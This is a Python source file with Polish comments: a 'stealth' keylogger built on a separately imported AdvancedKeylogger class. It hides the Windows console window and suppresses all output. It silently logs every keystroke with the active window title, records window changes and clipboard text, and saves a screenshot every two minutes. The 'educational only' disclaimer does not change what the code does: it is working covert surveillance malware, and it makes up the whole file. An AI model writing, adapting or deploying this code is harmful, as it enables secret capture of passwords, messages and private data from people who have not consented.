#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
KEYLOGGER STEALTH MODE - TYLKO DO CELÓW EDUKACYJNYCH!

⚠️  WAŻNE OSTRZEŻENIE PRAWNE ⚠️
Ten program jest narzędziem edukacyjnym do nauki o cyberbezpieczeństwie.
Używaj TYLKO z pełną autoryzacją i w legalnym kontekście.

Wersja stealth - działa w tle bez widocznego okna konsoli.
Rozszerzenie .pyw automatycznie ukrywa okno konsoli w Windows.
"""

import os
import sys
import platform
from datetime import datetime
from pathlib import Path

# Ukryj okno konsoli (dla .py zamiast .pyw)
if platform.system() == 'Windows':
    try:
        import ctypes
        # Ukryj okno konsoli
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except:
        pass

# Import głównej klasy keyloggera
try:
    from keylogger import AdvancedKeylogger
except ImportError:
    print("Błąd: Brak pliku keylogger.py w tym samym katalogu!")
    sys.exit(1)


class StealthKeylogger(AdvancedKeylogger):
    """
    Wersja stealth keyloggera - działa w tle bez interakcji użytkownika
    """

    def __init__(self, log_dir="logs_stealth", screenshot_interval=120):
        """Inicjalizacja stealth keyloggera z cichym trybem"""
        super().__init__(log_dir=log_dir, screenshot_interval=screenshot_interval)

        # Stwórz plik PID dla łatwego zatrzymania
        self.pid_file = Path("keylogger.pid")
        with open(self.pid_file, 'w') as f:
            f.write(str(os.getpid()))

        # Plik kontrolny do zatrzymania
        self.stop_file = Path("keylogger.stop")
        if self.stop_file.exists():
            self.stop_file.unlink()

    def start_stealth(self):
        """Uruchom w trybie stealth - bez outputu do konsoli"""
        import threading

        self.running = True

        # Zapis nagłówka
        header = f"=== Stealth Keylogger uruchomiony: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} ===\n"
        with open(self.keylog_file, 'w', encoding='utf-8') as f:
            f.write(header)
        with open(self.window_log_file, 'w', encoding='utf-8') as f:
            f.write(header)
        with open(self.clipboard_log_file, 'w', encoding='utf-8') as f:
            f.write(header)

        # Wątki monitorujące
        threading.Thread(target=self.periodic_screenshots, daemon=True).start()
        threading.Thread(target=self.monitor_active_window, daemon=True).start()
        threading.Thread(target=self.monitor_clipboard, daemon=True).start()
        threading.Thread(target=self.check_stop_signal, daemon=True).start()

        # Przechwytywanie klawiszy
        try:
            from pynput import keyboard
            with keyboard.Listener(on_press=self.on_press, on_release=self.on_release) as listener:
                listener.join()
        except:
            pass

    def check_stop_signal(self):
        """Sprawdza czy istnieje plik stop - jeśli tak, zatrzymaj"""
        import time
        while self.running:
            if self.stop_file.exists():
                self.running = False
                break
            time.sleep(5)

    # Nadpisanie metod aby nie wypisywać do konsoli
    def log_keystroke(self, key_name):
        """Loguje naciśnięcie klawisza - bez outputu"""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
        window = self.get_active_window()

        log_entry = f"[{timestamp}] [{window}] {key_name}\n"

        try:
            with open(self.keylog_file, 'a', encoding='utf-8') as f:
                f.write(log_entry)
        except:
            pass

    def monitor_active_window(self):
        """Monitoruje okna - bez outputu"""
        import time
        while self.running:
            try:
                window = self.get_active_window()
                if window != self.current_window and window != "Unknown":
                    self.current_window = window
                    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

                    log_entry = f"[{timestamp}] Zmiana okna: {window}\n"

                    with open(self.window_log_file, 'a', encoding='utf-8') as f:
                        f.write(log_entry)

                time.sleep(1)
            except:
                time.sleep(1)

    def monitor_clipboard(self):
        """Monitoruje schowek - bez outputu"""
        import time
        while self.running:
            try:
                clipboard_text = self.get_clipboard_text()

                if clipboard_text and clipboard_text != self.last_clipboard:
                    self.last_clipboard = clipboard_text
                    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

                    log_entry = f"[{timestamp}] Skopiowano:\n{clipboard_text}\n{'-'*50}\n"

                    with open(self.clipboard_log_file, 'a', encoding='utf-8') as f:
                        f.write(log_entry)

                time.sleep(2)
            except:
                time.sleep(2)

    def take_screenshot(self, reason="periodic"):
        """Robi screenshot - bez outputu"""
        try:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = self.screenshot_dir / f"screenshot_{timestamp}.png"

            from PIL import ImageGrab
            screenshot = ImageGrab.grab()
            screenshot.save(filename)
            return filename
        except:
            return None


def main():
    """Główna funkcja - stealth mode"""
    # Konfiguracja
    LOG_DIR = "logs_stealth"
    SCREENSHOT_INTERVAL = 120  # 2 minuty

    # Uruchom keylogger
    keylogger = StealthKeylogger(
        log_dir=LOG_DIR,
        screenshot_interval=SCREENSHOT_INTERVAL
    )

    try:
        keylogger.start_stealth()
    except:
        pass
    finally:
        # Cleanup
        if keylogger.pid_file.exists():
            keylogger.pid_file.unlink()


if __name__ == "__main__":
    main()
